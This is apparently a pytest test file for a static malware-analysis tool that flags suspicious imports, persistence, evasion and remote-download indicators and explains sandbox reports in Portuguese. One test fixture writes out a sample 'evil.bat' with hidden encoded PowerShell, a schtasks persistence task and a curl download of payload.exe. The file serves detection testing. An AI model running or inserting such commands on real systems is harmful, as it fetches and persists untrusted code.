"""Static analysis (no execution) + plain-language explanation."""

import struct

from sandboxlab.core.models import (
    FileEntry,
    NetworkAttempt,
    Report,
    ReportIsolation,
    ReportRequest,
)
from sandboxlab.core.static_analysis import analyze_file, enrich_report, explain_report


def _minimal_pe() -> bytes:
    """One-section PE32+ importing kernel32!CreateRemoteThread."""
    data = bytearray(0x600)
    data[0:2] = b"MZ"
    struct.pack_into("<I", data, 0x3C, 0x80)
    data[0x80:0x84] = b"PE\x00\x00"
    # COFF: machine, 1 section, opt size 240 (PE32+ headers + 16 dirs).
    struct.pack_into("<HHIIIHH", data, 0x84, 0x8664, 1, 0, 0, 0, 240, 0x0022)
    opt = 0x98
    struct.pack_into("<H", data, opt, 0x20B)
    struct.pack_into("<I", data, opt + 108, 16)  # NumberOfRvaAndSizes
    sect_rva = 0x1000
    # Import directory (index 1) -> section offset 0.
    struct.pack_into("<II", data, opt + 112 + 8, sect_rva, 40)
    # Section header at opt+240.
    sect = opt + 240
    data[sect : sect + 8] = b".text\x00\x00\x00"
    struct.pack_into("<IIII", data, sect + 8, 0x400, sect_rva, 0x400, 0x200)
    base = 0x200  # raw offset of the section
    # DLL name at section+0x80, ILT at +0x100, hint/name at +0x120.
    data[base + 0x80 : base + 0x80 + 13] = b"kernel32.dll\x00"
    struct.pack_into("<Q", data, base + 0x100, sect_rva + 0x120)
    struct.pack_into("<Q", data, base + 0x108, 0)
    struct.pack_into("<H", data, base + 0x120, 0)
    data[base + 0x122 : base + 0x122 + 19] = b"CreateRemoteThread\x00"
    # Import descriptor: OFT, stamp, fwd, Name, FT.
    struct.pack_into(
        "<IIIII", data, base, sect_rva + 0x100, 0, 0, sect_rva + 0x80, sect_rva + 0x100
    )
    return bytes(data)


def test_batch_script_indicators_and_urls(tmp_path):
    script = tmp_path / "evil.bat"
    script.write_text(
        "@echo off\n"
        "powershell -WindowStyle Hidden -EncodedCommand aGVsbG8=\n"
        "schtasks /create /tn evil /tr payload.exe\n"
        "curl http://192.168.1.50/payload.exe -o payload.exe\n",
        encoding="utf-8",
    )
    result = analyze_file(script)
    assert result["kind"] == "batch"
    categories = {i["category"] for i in result["indicators"]}
    assert "persistencia" in categories
    assert "execucao_remota" in categories
    assert "evasao" in categories
    assert result["urls"] == ["http://192.168.1.50/payload.exe"]
    assert "192.168.1.50" in result["ips"]


def test_clean_python_script_has_no_indicators(tmp_path):
    import hashlib

    script = tmp_path / "hello.py"
    content = b"print('ola mundo')\n"
    script.write_bytes(content)  # exact bytes: write_text would CRLF on Windows
    result = analyze_file(script)
    assert result["kind"] == "python"
    # Regressão: os primeiros 64 bytes (lidos p/ detetar o tipo) contam no hash.
    assert result["sha256"] == hashlib.sha256(content).hexdigest()
    assert result["indicators"] == []
    assert result["urls"] == []


def test_pe_imports_and_sections(tmp_path):
    exe = tmp_path / "prog.exe"
    exe.write_bytes(_minimal_pe())
    result = analyze_file(exe)
    assert result["kind"] == "pe"
    assert result["sections"][0]["name"] == ".text"
    assert "kernel32.dll" in result["imported_dlls"]
    suspicious = result["suspicious_imports"]
    assert len(suspicious) == 1
    assert suspicious[0]["function"] == "CreateRemoteThread"
    assert suspicious[0]["category"] == "injecao_processos"
    assert result["indicators"][0]["category"] == "injecao_processos"


def _report() -> Report:
    rep = Report(
        run_id="static1",
        started_at="2026-01-01T00:00:00+00:00",
        request=ReportRequest(binary="/x/prog", args=[], profile="strict"),
        isolation=ReportIsolation(level=1, backend="bwrap"),
    )
    rep.result.exit_code = 0
    rep.files.created = [FileEntry(path="a.txt", size_bytes=3, sha256="x" * 64)]
    rep.network.attempts = [
        NetworkAttempt(destination="example.com", port=443, count=2)
    ]
    rep.syscalls_blocked = ["openat"]
    return rep


def test_explanation_is_plain_language():
    lines = explain_report(_report())
    joined = "\n".join(lines)
    assert "criou 1 ficheiro" in joined
    assert "example.com:443" in joined
    assert "openat" in joined


def test_enrich_report_attaches_static_and_explanation(tmp_path):
    script = tmp_path / "prog.bat"
    script.write_text("schtasks /create /tn x /tr y.exe\n", encoding="utf-8")
    rep = _report()
    enrich_report(rep, script)
    assert rep.static is not None
    assert rep.static["kind"] == "batch"
    assert rep.explanation  # preenchida
    first_static = rep.static
    enrich_report(rep, script)  # idempotente: não reanalisa nem duplica
    assert rep.static is first_static
